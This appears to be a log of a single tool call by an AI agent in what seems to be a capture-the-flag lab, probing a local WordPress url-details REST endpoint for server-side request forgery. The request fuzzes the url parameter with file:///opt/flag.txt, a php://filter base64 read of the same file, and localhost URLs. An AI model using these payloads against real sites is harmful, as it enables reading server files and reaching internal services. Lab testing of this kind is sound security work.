# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"max-requests":4,"packet":"GET /?rest_route=/wp-block-editor/v1/url-details\u0026url={{params(u)}} HTTP/1.1\r\nHost: 127.0.0.1:32828\r\nUser-Agent: Mozilla/5.0\r\n\r\n","variables":{"u":["http://localhost/?p=1","file:///opt/flag.txt","http://127.0.0.1:32828/?p=1","php://filter/read=convert.base64-encode/resource=/opt/flag.txt"]}},"identifier":"url_details_ssrf"}
```

